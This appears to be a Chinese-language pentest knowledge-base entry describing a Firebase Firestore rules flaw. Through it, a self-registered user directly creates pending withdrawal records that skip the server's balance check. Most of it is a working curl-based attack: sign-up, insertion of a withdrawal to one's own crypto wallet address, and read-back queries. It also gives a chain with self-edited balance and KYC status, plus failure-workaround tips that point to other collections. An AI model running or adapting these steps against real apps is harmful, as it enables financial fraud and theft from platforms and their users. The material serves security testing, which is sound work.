# Firestore withdrawals 集合：已认证用户直插 pending 提现单，绕过云函数余额校验

配套条目：kb#631（同一套规则漏洞的自改 balance / 自过 KYC 面，PATCH `users/{uid}`）。
本条是**不同集合、不同写路径（create 新建文档，而非 PATCH 已有文档）**的独立实测结论，kb#631 里「其他集合 withdrawals 直接写一笔提现单」当时只是延伸设想，本条已实锤。

## 一、适用条件（前置）
1. 从目标前端取到 Firebase Web 配置：`/__/firebase/init.json` / `/firebase-messaging-sw.js` / bundle 内 `firebaseConfig` → `projectId` + `apiKey`（web apiKey 公开，不单独上报）。
2. 项目开放 Email/Password 自助注册（`accounts:signUp` 不返回 `OPERATION_NOT_ALLOWED` / `ADMIN_ONLY_OPERATION`）。
3. Firestore 中存在提现集合（本例 `withdrawals`），且后台管理端直接读该集合渲染审核队列。确认方式：在前端 bundle / Admin chunk 里 grep 集合名，典型写法
   `const n=js(Yt,"withdrawals"); fs(n, ui("createdAt","desc"))`  ← 按 createdAt 倒序全量读取
   后台用 `status` / `createdAt` / `userId` / `userEmail` / `rejectionReason` 渲染与审批。
4. 应用本应经云函数（本例 `requestWithdrawal`）做余额校验、扣减、生成 OTP；一旦该函数不可用（本例 503），前端就不再是唯一入口。

## 二、复现
```bash
PID='<projectId>'; KEY='<web apiKey>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"
MAIL="qa$(date +%s)@example.com"; PASS='Passw0rd!123'

# 1) 自助注册 → localId + idToken
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d "{\"email\":\"$MAIL\",\"password\":\"$PASS\",\"returnSecureToken\":true}"
# 200 {"localId":"<UID>","idToken":"<IDT>"}
UID_='<localId>'; IDT='<idToken>'

# 2) 直接新建一笔 pending 提现单（核心）
curl -sS -X POST "$BASE/documents/withdrawals" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d "{\"fields\":{
    \"userId\":{\"stringValue\":\"$UID_\"},
    \"userEmail\":{\"stringValue\":\"$MAIL\"},
    \"userName\":{\"stringValue\":\"QA Worker\"},
    \"amount\":{\"doubleValue\":50},
    \"method\":{\"stringValue\":\"USDT\"},
    \"walletType\":{\"stringValue\":\"<渠道名>\"},
    \"walletAddress\":{\"stringValue\":\"<你的收币地址>\"},
    \"status\":{\"stringValue\":\"pending\"},
    \"createdAt\":{\"timestampValue\":\"2026-11-09T22:58:06Z\"}}}"
# 200 {"name":"projects/<PID>/databases/(default)/documents/withdrawals/<DOCID>",
#      "fields":{..., "status":"pending", "amount":50 ...}}

# 3) 回读：结构化查询
curl -sS -X POST "$BASE:runQuery" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d "{\"structuredQuery\":{\"from\":[{\"collectionId\":\"withdrawals\"}],
       \"where\":{\"fieldFilter\":{\"field\":{\"fieldPath\":\"userEmail\"},
       \"op\":\"EQUAL\",\"value\":{\"stringValue\":\"$MAIL\"}}},\"limit\":5}}"
# 200 返回该 pending 单据

# 4) 点读
curl -sS "$BASE/documents/withdrawals/<DOCID>" -H "Authorization: Bearer $IDT"
# 200 同内容

# 5) 对照：正规云函数通道（证明落单绕过了服务端校验）
curl -sS -X POST "https://us-central1-$PID.cloudfunctions.net/requestWithdrawal" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d "{\"data\":{\"amount\":50,\"method\":\"USDT\",\"walletType\":\"<渠道名>\",
       \"details\":{\"walletAddress\":\"<你的收币地址>\"},\"userName\":\"QA Worker\",
       \"userEmail\":\"$MAIL\",\"passwordInput\":\"<提现密码>\"}}"
# 目标实测：503 <h1>Error: Server Error</h1><h2>The service you requested is not available yet.</h2>
# generateOTP 同样 503
```

## 三、判据
- **落单成功**：create 返 200，回包 `name` 带新 DOCID，`fields.status=pending`、`fields.amount` == 提交值。
- **真落库**（缺一不算实锤）：`runQuery`（或 GET 该 DOCID）用同一 idToken 能读回同一单据，`amount` 为 doubleValue、`status` 为 pending。
- **绕过成立**：正规 `requestWithdrawal` 云函数返回 5xx/不可用或虽可用但未做余额校验；而 Firestore 直写成功——即单据进入后台审核队列时没有任何服务端余额校验/扣减。
- **在队列中可见**：后台读取路径（集合名 + 排序字段 createdAt）与前端代码一致；可用 status=pending / userEmail 过滤确认。

## 四、影响链
1. 任意人自助注册 → 直插 pending 提现单，管理端审核队列出现伪造单据（社工/诱导人工放款、污染对账、压垮审核）。
2. 配合 kb#631（可自改 `users/{uid}.balance`、`verificationStatus=verified`、`status=approved`、`withdrawPassword`），形成「零成本自造余额 + 自过实名 + 自带提现单」的完整链路；若后台仅凭队列单据字段审批，即为可直接提走的资金。
3. 同族集合可一并测：`deposits`（虚充值）、`orders`（虚成交/改价）、`config`（改手续费/汇率/通道开关）；写侧若与读侧规则分支不同，GET 403 不代表 create 403。

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| 403 PERMISSION_DENIED | 该集合有 create 规则；换 `deposits`/`orders`/`tickets`，或改 PATCH 一个已存在文档 |
| 400 INVALID_ARGUMENT | 类型写错：金额 `doubleValue`/`integerValue`、时间 `timestampValue`(RFC3339)、布尔 `booleanValue` |
| 404 NOT_FOUND | 路径拼错，`databases/(default)` 括号必须保留 |
| 200 但后台队列看不到 | 字段名/时间格式与后台读取条件不符（后台按 `createdAt desc` 排序，缺 createdAt 会排到末尾），或后台读的是另一 project/集合 |
| signUp OPERATION_NOT_ALLOWED | 注册关闭；改用站点登录抓 idToken 或 Anonymous 登录 |
| create 403 但 PATCH 200 | 读写/create-update 走不同规则分支，按每个动作分别试，别用一个结果推全局 |

## 六、清洗
落单会在生产库留真实数据。记录 DOCID 交甲方删除；同账号不要重复刷单，避免污染审核队列。